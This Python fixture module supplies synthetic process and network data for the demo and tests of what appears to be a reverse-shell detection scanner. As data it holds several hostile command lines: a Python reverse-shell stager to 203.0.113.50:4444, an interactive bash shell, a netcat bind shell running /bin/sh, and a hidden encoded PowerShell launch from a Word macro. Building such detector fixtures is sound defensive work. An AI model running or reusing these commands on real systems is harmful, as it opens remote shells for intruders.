"""Synthetic snapshot used by ``rsd scan --demo`` and the test suite.

The demo models a small estate with one compromised web host, one normal SSH
session, one developer server, and one phishing chain. Nothing here touches
the real machine; it exists so the scoring can be reviewed deterministically.
"""

from __future__ import annotations

from .models import Conn, Proc

DEMO_PLATFORM = "posix"


def demo_data() -> tuple[dict[int, Proc], list[Conn]]:
    procs: list[Proc] = [
        # Healthy baseline
        Proc(1, 0, "systemd", "/usr/lib/systemd/systemd", ("/sbin/init",), "root",
             1700000000.0, "/", ""),
        Proc(4000, 1, "nginx", "/usr/sbin/nginx", ("nginx: worker process",), "www-data",
             1700000100.0, "/", ""),
        # Normal SSH login: shell has socket stdio, but a pty and sshd parent
        Proc(5000, 1, "sshd", "/usr/sbin/sshd", ("sshd: muzammil",), "root",
             1700000200.0, "/", ""),
        Proc(5001, 5000, "bash", "/usr/bin/bash", ("-bash",), "muzammil",
             1700000210.0, "/home/muzammil", "pts/0", True, (0, 1, 2)),
        # Local dev server talking to local Postgres: no finding
        Proc(6000, 1, "node", "/usr/bin/node", ("node", "server.js"), "dev",
             1700000300.0, "/home/dev/app", ""),
        # Web RCE -> reverse shell on 4444
        Proc(4242, 4000, "bash", "/usr/bin/bash", ("bash", "-i"), "www-data",
             1700000400.0, "/var/www", "", True, (0, 1, 2)),
        # Interpreted stager with a marker, no socket stdio
        Proc(4243, 4000, "python3", "/usr/bin/python3",
             ("python3", "-c", "import socket,subprocess;s=socket.socket();s.connect(('203.0.113.50',4444))"),
             "www-data", 1700000410.0, "/var/www", ""),
        # Office -> encoded PowerShell
        Proc(7000, 1, "winword.exe", r"C:\Program Files\Microsoft Office\WINWORD.EXE",
             ("WINWORD.EXE", "invoice.docm"), r"CORP\muzammil", 1700000500.0, r"C:\Users\muzammil", ""),
        Proc(7100, 7000, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
             ("powershell.exe", "-nop", "-w", "hidden", "-enc",
              "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQA="),
             r"CORP\muzammil", 1700000505.0, r"C:\Users\muzammil", ""),
        # Bind shell listener
        Proc(8100, 1, "nc", "/usr/bin/nc", ("nc", "-lvnp", "9001", "-e", "/bin/sh"),
             "root", 1700000600.0, "/tmp", ""),
        # Masquerading interpreter in temp
        Proc(9100, 1, "kworker", "/tmp/.x/sh", ("/tmp/.x/sh",), "root",
             1700000700.0, "/tmp", "", True, (0, 1)),
    ]
    procs_by_id = {p.pid: p for p in procs}

    conns = [
        Conn(5001, "10.0.0.20", 22, "10.0.0.99", 51000, "ESTABLISHED"),
        Conn(6000, "127.0.0.1", 3000, "127.0.0.1", 5432, "ESTABLISHED"),
        Conn(4242, "10.0.0.5", 51234, "203.0.113.9", 4444, "ESTABLISHED"),
        Conn(4243, "10.0.0.5", 51235, "203.0.113.50", 4444, "ESTABLISHED"),
        Conn(9100, "10.0.0.5", 51236, "203.0.113.77", 9001, "ESTABLISHED"),
        Conn(7100, "10.0.0.5", 51237, "203.0.113.88", 443, "ESTABLISHED"),
    ]
    return procs_by_id, conns
